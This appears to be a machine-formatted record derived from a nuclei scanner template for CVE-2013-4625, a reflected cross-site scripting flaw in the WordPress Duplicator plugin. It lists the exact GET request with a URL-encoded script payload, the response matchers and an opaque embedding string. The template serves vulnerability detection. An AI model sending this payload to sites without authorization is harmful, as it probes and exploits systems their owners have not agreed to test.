# Slot: bbffbdda87bb0b0c
## Domain
security/nuclei/medium

## Invariant
WordPress Plugin Duplicator < 0.4.5 - Cross-Site Scripting

## Context
tags: cve2013, cve, seclists, wordpress, xss, wp-plugin, packetstorm, cory_lamle, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2013/CVE-2013-4625.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/duplicator/files/installer.cleanup.php?remove=1&package=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['Duplicator - WordPress Migration'] cond=or
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6uQD+gro+wsBDAwEDggL7/IX+OEMCAfp5AL68//FDO/18BwDAQUBFf8J8AD58wMCCfoe5QUPC/caDu8FAQDPI/4b7/3yCPkNCBgGCQH48wMHDAr6DAcCAhns8ukn9ej+EOjof/ABAAAZ/t3pAwQF+Rzg++nyBwsXBfkTCwYQARYNGwQPAgYH/woFHfj6D/308x7iGP368hry8vQeFggCCA0BBSz90gAY8/D9APzu8Pf6GAkC/ADnFvvz/wALIejz/QQMBvv+DeYcCQgJ5wb+5wb+/P8I/fQK7RgVBe0E9JH1AAfv8QH+9RISFAPu/ggS5+4M//X97hT8KxMN7wQUEdoKA/4IAAn8DwblB/z0+QgK/vf/Cxj36vz49gLxAfYF/RLkJ/P3IwcDAAXs9fcODAMM9/4C9/0cEPfu4+8T95r6FQ/x+g7S8vv4GvH9Bx0L7/8G+vc/GP7//RUDCOP3DfoGBwj/FfjxBe7w/PALAAQKCAX8/AcO9ez//ALqCxL8

## Metadata
- source: marked
- severity: medium
